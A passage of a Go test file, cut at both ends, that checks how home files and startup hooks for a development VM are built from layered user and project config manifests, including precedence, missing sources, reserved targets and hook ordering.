		".a: nope-a\n"+
		".b: nope-b\n"+
		".c: nope-c\n"+
		".d: nope-d\n"+
		".e: nope-e\n")
	_, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil || !has {
		t.Fatalf("BuildHomeFilesWithModes: has=%v err=%v", has, err)
	}
	if len(missing) != 5 {
		t.Errorf("missing = %v, want 5 entries", missing)
	}
}

func TestBuildHomeFilesReportsAllUnreadableSources(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	var lines []string
	for _, name := range []string{"a", "b", "c", "d", "e"} {
		if err := os.Mkdir(filepath.Join(proj, name), 0o755); err != nil {
			t.Fatal(err)
		}
		lines = append(lines, "."+name+": "+name)
	}
	// The manifest lives next to the directories so each source Stats fine and
	// only ReadFile fails, exercising the read-error continue.
	writeHomeConfig(t, proj, strings.Join(lines, "\n")+"\n")
	_, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil || !has {
		t.Fatalf("BuildHomeFilesWithModes: has=%v err=%v", has, err)
	}
	if len(missing) != 5 {
		t.Errorf("missing = %v, want 5 entries", missing)
	}
}

func TestBuildHomeFilesNoManifest(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if has {
		t.Error("expected has=false when no manifest exists")
	}
	if len(files) != 0 {
		t.Errorf("expected no files, got %v", files)
	}
	if len(missing) != 0 {
		t.Errorf("expected no missing sources, got %v", missing)
	}
}

func TestBuildHomeFilesRejectsInvalidUserManifest(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n  source: [\n")
	if _, _, _, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil); err == nil {
		t.Fatal("expected an error for an invalid user manifest")
	}
}

func TestBuildHomeFilesReadsUserManifest(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	home, err := configpaths.Get().UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WriteFile(t, home, ".gitconfig", "user=x\n")
	writeHomeConfig(t, user, ".gitconfig:\n")
	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if len(missing) != 0 {
		t.Errorf("expected no missing sources, got %v", missing)
	}
	want := "/home/dev/.gitconfig"
	if _, ok := files[want]; !ok {
		t.Errorf("expected file at %s, got %v", want, files)
	}
}

func TestBuildHomeFilesReportsLoadErrorWithHasFalse(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(user, "config.yaml"), "home: [\n")

	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err == nil {
		t.Fatal("expected a load error from an invalid user config")
	}
	if files != nil || missing != nil || has {
		t.Errorf("on error want (nil, nil, false), got files=%v missing=%v has=%v", files, missing, has)
	}
}

func TestBuildHomeFilesContinuesPastMissingSource(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "present.txt"), "data")
	// The missing source sorts first, so it must not stop the later present one.
	writeHomeConfig(t, proj, ""+
		".aaa.txt: ./absent.txt\n"+
		".zzz.txt: ./present.txt\n")

	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true for a present manifest")
	}
	if len(missing) != 1 || !strings.HasSuffix(missing[0], "absent.txt") {
		t.Errorf("missing = %v, want the absent source", missing)
	}
	if _, ok := files[filepath.Join(vmHome, ".zzz.txt")]; !ok {
		t.Errorf("the present source after a missing one must still be built, got %v", files)
	}
}

func TestBuildHomeFilesSkipsMissingSource(t *testing.T) {
	// The mocked home is an empty temp dir, so the empty-source default
	// (host $HOME/.gitconfig) deterministically does not exist.
	configpathstest.WithMockConfigPaths(t)
	home, err := configpaths.Get().UserHomeDir()
	if err != nil {
		t.Fatal(err)
	}
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n")
	files, missing, _, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if _, ok := files["/home/dev/.gitconfig"]; ok {
		t.Error("expected missing source to be skipped, but entry present")
	}
	if len(missing) != 1 {
		t.Fatalf("expected 1 missing source, got %v", missing)
	}
	want := filepath.Join(home, ".gitconfig")
	if missing[0] != want {
		t.Errorf("missing source = %q, want %q", missing[0], want)
	}
}

func TestBuildHomeFilesRejectsReservedTarget(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, proj, ".config/opencode/opencode.jsonc:\n")
	if _, _, _, err := BuildHomeFilesWithModes(
		[]string{user, proj},
		vmHome,
		[]string{".config/opencode/opencode.jsonc"},
	); err == nil {
		t.Error("expected an error for a reserved home target")
	}
}

func TestBuildHomeFilesReadsBytesByVMPath(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()

	// project manifest with an absolute source
	src := filepath.Join(proj, "cfg.toml")
	testutil.WritePath(t, src, "k=v\n")
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: "+src+"\n")

	files, _, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	want := map[string][]byte{
		"/home/dev/.config/tool/cfg.toml": []byte("k=v\n"),
	}
	if got := homeContents(files); !reflect.DeepEqual(got, want) {
		t.Errorf("got %v, want %v", got, want)
	}
}

func TestBuildHomeFilesWithModesPreservesSourceMode(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	source := filepath.Join(proj, "launcher.sh")
	testutil.WritePath(t, source, "#!/bin/sh\n")
	if err := os.Chmod(source, 0o755); err != nil {
		t.Fatal(err)
	}
	writeHomeConfig(t, proj, ".config/tool/launcher.sh: ./launcher.sh\n")

	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has || len(missing) != 0 {
		t.Fatalf("has = %v, missing = %v; want manifest without missing sources", has, missing)
	}
	file, ok := files["/home/dev/.config/tool/launcher.sh"]
	if !ok {
		t.Fatalf("home file missing: %v", files)
	}
	if string(file.Data) != "#!/bin/sh\n" {
		t.Errorf("file content = %q, want shebang", file.Data)
	}
	if file.Mode.Perm() != 0o755 {
		t.Errorf("file mode = %o, want 755", file.Mode.Perm())
	}
}

// TestBuildHomeFilesWithModesReportsUnreadableSourceAsMissing verifies a source
// that exists but cannot be read as a file (here, a directory) is treated as a
// missing source rather than a fatal error, so a stale home entry never blocks
// VM setup.
func TestBuildHomeFilesWithModesReportsUnreadableSourceAsMissing(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	sourceDir := filepath.Join(proj, "not-a-file")
	if err := os.Mkdir(sourceDir, 0o755); err != nil {
		t.Fatal(err)
	}
	writeHomeConfig(t, proj, ".config/tool/x: "+sourceDir+"\n")

	files, missing, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	if len(files) != 0 {
		t.Errorf("unreadable source must yield no home file, got %v", files)
	}
	if len(missing) != 1 || missing[0] != sourceDir {
		t.Errorf("missing = %v, want [%q]", missing, sourceDir)
	}
}

func TestBuildHomeFilesReadsProjectRelativeSourceFromProjectDir(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()

	// project manifest with a source relative to the project manifest dir
	if err := os.MkdirAll(filepath.Join(proj, "tool"), 0o755); err != nil {
		t.Fatal(err)
	}
	testutil.WriteFile(t, proj, "tool/cfg.toml", "k=v\n")
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: ./tool/cfg.toml\n")

	files, _, has, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if !has {
		t.Fatal("expected has=true")
	}
	want := map[string][]byte{
		"/home/dev/.config/tool/cfg.toml": []byte("k=v\n"),
	}
	if got := homeContents(files); !reflect.DeepEqual(got, want) {
		t.Errorf("got %v, want %v", got, want)
	}
}

// TestDescribeLayersKeepsUserOnlyKeys covers the half of the retired
// MergeManifests wrapper's behaviour that TestDescribeLayersProjectWinsOnOverlap
// does not: a key only the user layer declares survives the merge.
func TestDescribeLayersKeepsUserOnlyKeys(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".ssh/config:\n")
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: ./tool.toml\n")

	layers, _, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	for _, p := range pairs {
		if p[0] == "/home/dev/.ssh/config" {
			return
		}
	}
	t.Errorf("a key only the user layer declares should remain, got %v", pairs)
}

func TestDescribeLayersRejectsReservedTarget(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, proj, ".pi/agent/settings.json:\n")
	layers, _, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	if _, err := DescribeLayers(layers, vmHome, []string{".pi/agent/settings.json"}); err == nil {
		t.Error("expected an error for a reserved home target")
	}
}

func TestDescribeLayersResolvesProjectRelativeAgainstProjectDir(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: ./tool/cfg.toml\n")

	layers, _, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	want := filepath.Join(proj, "tool/cfg.toml")
	var src string
	for _, p := range pairs {
		if p[0] == "/home/dev/.config/tool/cfg.toml" {
			src = p[1]
		}
	}
	if src != want {
		t.Errorf("got source %q, want %q", src, want)
	}
}

func TestDescribeLayersSortsPairsByVMPath(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, proj, ""+
		".zshrc:\n"+
		".a:\n"+
		".M:\n"+
		".config/tool/cfg.toml: ./cfg.toml\n"+
		".b:\n")

	layers, _, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	var paths []string
	for _, p := range pairs {
		paths = append(paths, p[0])
	}
	want := []string{
		"/home/dev/.M",
		"/home/dev/.a",
		"/home/dev/.b",
		"/home/dev/.config/tool/cfg.toml",
		"/home/dev/.zshrc",
	}
	if diff := cmp.Diff(want, paths); diff != "" {
		t.Errorf("DescribeLayers pairs not sorted by VM path:\ngot  %v\nwant %v (-want +got):\n%s", paths, want, diff)
	}
}

// TestBuildHomeFilesCollapsesSpellingsOfOneVM: two spellings of one VM path
// stay two manifest keys, so provisioning installs one source under the path
// and drops the other. A binding decision cannot treat the dropped entry as
// replaced, so a moved target is matched by its exact manifest spelling only
// (secretbinding.Request.MovedHomeTargets).
func TestBuildHomeFilesCollapsesSpellingsOfOneVM(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "plain.json"), `{"KEY":"sk-plain"}`)
	testutil.WritePath(t, filepath.Join(proj, "placeholder.json"), `{"KEY":"${KEY}"}`)
	writeHomeConfig(t, proj, ""+
		".codex/auth.json: plain.json\n"+
		".codex/auth.json/: placeholder.json\n")

	files, _, _, err := BuildHomeFilesWithModes([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHomeFilesWithModes: %v", err)
	}
	if len(files) != 1 {
		t.Fatalf("got %d provisioned files, want one VM path: %v", len(files), files)
	}
	if got := string(files["/home/dev/.codex/auth.json"].Data); got != `{"KEY":"${KEY}"}` {
		t.Errorf("the later raw-sorted spelling did not overwrite the earlier one: %s", got)
	}
}

// TestHomeTargetPrecedenceNormalizesSpellings pins that a group target "b" and
// a project target "./b" are one VM target before precedence is applied:
// provisioning uses the project bytes and one hook, and config home lists one
// mapping instead of two.
func TestHomeTargetPrecedenceNormalizesSpellings(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	group := t.TempDir()
	project := t.TempDir()
	testutil.WriteFile(t, group, "group.txt", "group-old\n")
	testutil.WriteFile(t, group, "group.sh", "#!/bin/sh\necho group\n")
	testutil.WriteFile(t, project, "project.txt", "project-new\n")
	testutil.WriteFile(t, project, "project.sh", "#!/bin/sh\necho project\n")
	writeHomeConfig(t, group, ""+
		"b: group.txt\n"+
		"hook.sh:\n  source: group.sh\n  hook: startup\n")
	writeHomeConfig(t, project, ""+
		"./b: project.txt\n"+
		"./hook.sh:\n  source: project.sh\n  hook: startup\n")

	files, _, _, err := BuildHomeFilesWithModes([]string{group, project}, vmHome, nil)
	require.NoError(t, err)
	require.Len(t, files, 2)
	if got, want := string(files["/home/dev/b"].Data), "project-new\n"; got != want {
		t.Errorf("b content = %q, want project %q", got, want)
	}
	if got, want := files["/home/dev/b"].Key, "./b"; got != want {
		t.Errorf("b key = %q, want %q", got, want)
	}

	hooks, err := BuildHooks([]string{group, project}, vmHome, nil)
	require.NoError(t, err)
	require.Len(t, hooks, 1)
	require.Equal(t, "/home/dev/hook.sh", hooks[0].Target)
	require.Equal(t, filepath.Join(project, "project.sh"), hooks[0].Source)

	layers, _, err := LoadLayers([]string{group, project})
	require.NoError(t, err)
	pairs, err := DescribeLayers(layers, vmHome, nil)
	require.NoError(t, err)
	wantPairs := [][2]string{
		{"/home/dev/b", filepath.Join(project, "project.txt")},
		{"/home/dev/hook.sh", filepath.Join(project, "project.sh")},
	}
	require.Equal(t, wantPairs, pairs)
}

func TestDescribeLayersProjectWinsOnOverlap(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".config/tool/cfg.toml: ./user.toml\n")
	writeHomeConfig(t, proj, ".config/tool/cfg.toml: ./proj.toml\n")

	layers, _, err := LoadLayers([]string{user, proj})
	if err != nil {
		t.Fatalf("LoadLayers: %v", err)
	}
	pairs, err := DescribeLayers(layers, vmHome, nil)
	if err != nil {
		t.Fatalf("DescribeLayers: %v", err)
	}
	if len(pairs) != 1 {
		t.Fatalf("expected exactly 1 pair (project wins), got %d: %v", len(pairs), pairs)
	}
	want := filepath.Join(proj, "proj.toml")
	if pairs[0][1] != want {
		t.Errorf("expected project source %q, got %q", want, pairs[0][1])
	}
}

func TestDescribePairLess(t *testing.T) {
	a := [2]string{"/a", "src-a"}
	b := [2]string{"/b", "src-b"}
	if !describePairLess(a, b) {
		t.Error("/a must sort before /b")
	}
	if describePairLess(b, a) {
		t.Error("/b must not sort before /a")
	}
	if describePairLess(a, a) {
		t.Error("equal targets must not sort before each other")
	}
}

func TestHasShebang(t *testing.T) {
	cases := []struct {
		name string
		body string
		want bool
	}{
		{"plain sh", "#!/bin/sh\n", true},
		{"bash", "#!/bin/bash\necho hi\n", true},
		{"env bash", "#!/usr/bin/env bash\n", true},
		{"with spaces", "#!/usr/bin/env python3\n", true},
		{"with arg", "#!/bin/bash -e\n", true},
		{"no shebang", "echo hi\n", false},
		{"empty file", "", false},
		{"hash bang only", "#!", true},
		{"single hash", "#", false},
		{"bang without hash", "x!", false},
		{"hash without bang", "#x", false},
		{"bare marker", "#! \n", true},
		{"crlf shebang", "#!/bin/bash\r\n", true},
		{"no trailing newline", "#!/bin/bash", true},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := hasShebang([]byte(tc.body)); got != tc.want {
				t.Errorf("hasShebang(%q) = %v, want %v", tc.body, got, tc.want)
			}
		})
	}
}

// TestBuildHooksSkipsNonStartupEntries pins that a non-hook entry is skipped,
// not promoted into a hook, even when its source exists.
func TestBuildHooksSkipsNonStartupEntries(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "a.sh"), "#!/bin/sh\n")
	testutil.WritePath(t, filepath.Join(proj, "b.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		".a:\n  source: a.sh\n"+
		".b:\n  source: b.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 || hooks[0].Target != "/home/dev/.b" {
		t.Errorf("hooks = %v, want only /home/dev/.b", hooks)
	}
}

// TestBuildHooksSkipsNonHookEntriesWithInvalidTarget pins that BuildHooks
// ignores a non-hook entry whose target is invalid instead of failing the
// whole hook build, while still emitting the valid hooks beside it.
func TestBuildHooksSkipsNonHookEntriesWithInvalidTarget(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "b.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		"../evil: foo\n"+
		".b:\n  source: b.sh\n  hook: startup\n")

	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 || hooks[0].Target != "/home/dev/.b" {
		t.Errorf("hooks = %v, want only /home/dev/.b", hooks)
	}
}

// TestBuildHooksContinuesPastMissingSource pins that a hook whose source is
// missing is skipped and later hooks are still processed.
func TestBuildHooksContinuesPastMissingSource(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "b.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		".a:\n  source: missing-a.sh\n  hook: startup\n"+
		".b:\n  source: b.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 || hooks[0].Target != "/home/dev/.b" {
		t.Errorf("hooks = %v, want only /home/dev/.b", hooks)
	}
}

// TestBuildHooksSortsByVMTargetOrder pins that BuildHooks re-orders by the
// resolved VM target, not by the manifest key: the keys "./b" and "a" iterate
// in the opposite order to their VM targets, so the final sort must reorder
// them.
func TestBuildHooksSortsByVMTargetOrder(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "a.sh"), "#!/bin/sh\n")
	testutil.WritePath(t, filepath.Join(proj, "b.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		"./b:\n  source: b.sh\n  hook: startup\n"+
		"a:\n  source: a.sh\n  hook: startup\n")

	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	want := []string{"/home/dev/a", "/home/dev/b"}
	if len(hooks) != 2 || hooks[0].Target != want[0] || hooks[1].Target != want[1] {
		t.Errorf("hooks = %v, want targets %v", hooks, want)
	}
}

func TestBuildHooksRejectsInvalidUserManifest(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	writeHomeConfig(t, user, ".gitconfig:\n  source: [\n")
	if _, err := BuildHooks([]string{user, proj}, vmHome, nil); err == nil {
		t.Fatal("expected an error for an invalid user manifest")
	}
}

func TestBuildHooksRejectsReservedTarget(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "s.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: s.sh\n  hook: startup\n")
	if _, err := BuildHooks([]string{user, proj}, vmHome, []string{".vpn/connect.sh"}); err == nil {
		t.Fatal("expected an error for a reserved hook target")
	}
}

func TestBuildHooksFiltersAndSorts(t *testing.T) {
	configpathstest.WithMockConfigPaths(t)
	user := t.TempDir()
	proj := t.TempDir()

	// Only .vpn/connect.sh is marked hook: startup and its source exists.
	if err := os.MkdirAll(filepath.Join(proj, "vpn"), 0o755); err != nil {
		t.Fatal(err)
	}
	testutil.WritePath(t, filepath.Join(proj, "vpn/connect.sh"), "#!/bin/sh\necho hi\n")
	writeHomeConfig(t, proj, ""+
		".vpn/connect.sh:\n  source: vpn/connect.sh\n  hook: startup\n  root: true\n"+
		".zshrc:\n")

	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	want := []HookSpec{
		{
			Target:     "/home/dev/.vpn/connect.sh",
			Source:     filepath.Join(proj, "vpn/connect.sh"),
			HasShebang: true,
			Root:       true,
			Phase:      HookPhaseStartup,
		},
	}
	if diff := cmp.Diff(want, hooks); diff != "" {
		t.Errorf("got %v, want %v (-want +got):\n%s", hooks, want, diff)
	}
}

func TestBuildHooksSkipsMissingSource(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	// hook entry whose source file does not exist on the host
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: vpn/connect.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 0 {
		t.Errorf("expected no hooks for missing source, got %v", hooks)
	}
}

func TestBuildHooksProjectWinsOnOverlap(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	if err := os.MkdirAll(filepath.Join(proj, "vpn"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(filepath.Join(user, "vpn"), 0o755); err != nil {
		t.Fatal(err)
	}
	testutil.WritePath(t, filepath.Join(proj, "vpn/connect.sh"), "#!/bin/sh\necho proj\n")
	testutil.WritePath(t, filepath.Join(user, "vpn/connect.sh"), "#!/bin/sh\necho user\n")
	writeHomeConfig(t, user, ".vpn/connect.sh:\n  source: vpn/connect.sh\n  hook: startup\n  root: true\n")
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: vpn/connect.sh\n  hook: startup\n  root: true\n")

	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 {
		t.Fatalf("expected exactly 1 hook (project wins), got %d: %v", len(hooks), hooks)
	}
	want := filepath.Join(proj, "vpn/connect.sh")
	if hooks[0].Source != want {
		t.Errorf("expected project source %q, got %q", want, hooks[0].Source)
	}
}

func TestBuildHooksCapturesShebang(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "connect.sh"), "#!/bin/bash\n")
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: connect.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 || !hooks[0].HasShebang {
		t.Errorf("hooks = %v, want a hook with a shebang", hooks)
	}
}

func TestBuildHooksCapturesEnvShebang(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "connect.sh"), "#!/usr/bin/env bash\n")
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: connect.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 {
		t.Fatalf("hooks = %v, want 1 hook", hooks)
	}
	if !hooks[0].HasShebang {
		t.Errorf("hooks[0].HasShebang = %v, want true", hooks[0].HasShebang)
	}
}

func TestBuildHooksNoShebangFallsBack(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "connect.sh"), "echo hi\n")
	writeHomeConfig(t, proj, ".vpn/connect.sh:\n  source: connect.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 1 {
		t.Fatalf("hooks = %v, want 1 hook", hooks)
	}
	if hooks[0].HasShebang {
		t.Errorf("hooks[0].HasShebang = %v, want false", hooks[0].HasShebang)
	}
}

func TestBuildHooksSortsByTarget(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "a.sh"), "#!/bin/sh\n")
	testutil.WritePath(t, filepath.Join(proj, "b.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		".b:\n  source: b.sh\n  hook: startup\n"+
		".a:\n  source: a.sh\n  hook: startup\n")
	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	if len(hooks) != 2 || hooks[0].Target != "/home/dev/.a" || hooks[1].Target != "/home/dev/.b" {
		t.Errorf("hooks not sorted by target: %v", hooks)
	}
}

func TestBuildHooksSortsByPhaseOrderThenTarget(t *testing.T) {
	user := t.TempDir()
	proj := t.TempDir()
	testutil.WritePath(t, filepath.Join(proj, "hook.sh"), "#!/bin/sh\n")
	writeHomeConfig(t, proj, ""+
		".ready-first:\n  source: hook.sh\n  hook: ready\n"+
		".docker-b:\n  source: hook.sh\n  hook: docker\n  order: 5\n"+
		".startup-z:\n  source: hook.sh\n  hook: startup\n  order: 10\n"+
		".startup-a:\n  source: hook.sh\n  hook: startup\n  order: 10\n"+
		".startup-b:\n  source: hook.sh\n  hook: startup\n  order: -1\n  detached: true\n"+
		".docker-a:\n  source: hook.sh\n  hook: docker\n  order: -100\n")

	hooks, err := BuildHooks([]string{user, proj}, vmHome, nil)
	if err != nil {
		t.Fatalf("BuildHooks: %v", err)
	}
	got := make([]string, len(hooks))
	for i, hook := range hooks {
		got[i] = hook.Target
	}
	want := []string{
		"/home/dev/.startup-b",
		"/home/dev/.startup-a",
		"/home/dev/.startup-z",
		"/home/dev/.docker-a",
		"/home/dev/.docker-b",
		"/home/dev/.ready-first",
	}
	if diff := cmp.Diff(want, got); diff != "" {
		t.Errorf("hook order = %v, want %v (-want +got):\n%s", got, want, diff)
	}
	if !hooks[0].Detached || hooks[0].Order != -1 || hooks[0].Phase != HookPhaseStartup {
		t.Errorf("startup-b = %+v, want detached startup hook with order -1", hooks[0])
	}
}

func TestHookPhaseRank(t *testing.T) {
	cases := []struct {
		phase HookPhase
		want  int
	}{
		{HookPhaseStartup, 0},
		{"", 0},
		{HookPhaseDocker, 1},
		{HookPhaseReady, 2},
		{"future", 3},
	}
	for _, tc := range cases {
		if got := hookPhaseRank(tc.phase); got != tc.want {
			t.Errorf("hookPhaseRank(%q) = %d, want %d", tc.phase, got, tc.want)
		}
	}
}

func TestHookSpecLess(t *testing.T) {
	cases := []struct {
		name string
		a, b HookSpec
		want bool
	}{
		{"same phase order zero target", HookSpec{Target: "/a"}, HookSpec{Target: "/b"}, true},
		{"same phase target reverse", HookSpec{Target: "/b"}, HookSpec{Target: "/a"}, false},
		{"equal", HookSpec{Target: "/a"}, HookSpec{Target: "/a"}, false},
		{
			"startup before docker",
			HookSpec{Phase: HookPhaseStartup, Target: "/z"},
			HookSpec{Phase: HookPhaseDocker, Target: "/a"},
			true,
		},
		{
			"docker before ready",
			HookSpec{Phase: HookPhaseDocker, Target: "/z"},
			HookSpec{Phase: HookPhaseReady, Target: "/a"},
			true,
		},
		{
			"empty phase is startup",
			HookSpec{Phase: "", Order: 1, Target: "/z"},
			HookSpec{Phase: HookPhaseStartup, Order: 2, Target: "/a"},
			true,
		},
		{
			"lower order first",
			HookSpec{Phase: HookPhaseDocker, Order: -1, Target: "/z"},
			HookSpec{Phase: HookPhaseDocker, Order: 0, Target: "/a"},
			true,
		},
		{
			"higher order later",
			HookSpec{Phase: HookPhaseDocker, Order: 5, Target: "/a"},
			HookSpec{Phase: HookPhaseDocker, Order: 1, Target: "/z"},
			false,
		},
		{
			"same order uses target",
			HookSpec{Phase: HookPhaseDocker, Order: 5, Target: "/a"},
			HookSpec{Phase: HookPhaseDocker, Order: 5, Target: "/z"},
			true,
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := hookSpecLess(tc.a, tc.b); got != tc.want {
				t.Errorf("hookSpecLess(%+v, %+v) = %v, want %v", tc.a, tc.b, got, tc.want)
			}
		})
	}
}

const vmHome = "/home/dev"

// testData wraps an inner home body under a top-level home: key and writes it
// as the user config file.
func writeHomeConfig(t *testing.T, dir, body string) {
	t.Helper()
	var sb strings.Builder
	sb.WriteString("home:\n")
	for line := range strings.SplitSeq(body, "\n") {
		if strings.TrimSpace(line) == "" {
			continue
		}
		sb.WriteString("  " + line + "\n")
	}
	testutil.WriteFile(t, dir, "config.yaml", sb.String())
}

// homeContents reduces the with-modes result to the byte map the retired
// BuildHomeFiles wrapper returned, so these tests keep asserting exactly the
// content they asserted before the wrapper was deleted.
func homeContents(files map[string]HomeFile) map[string][]byte {
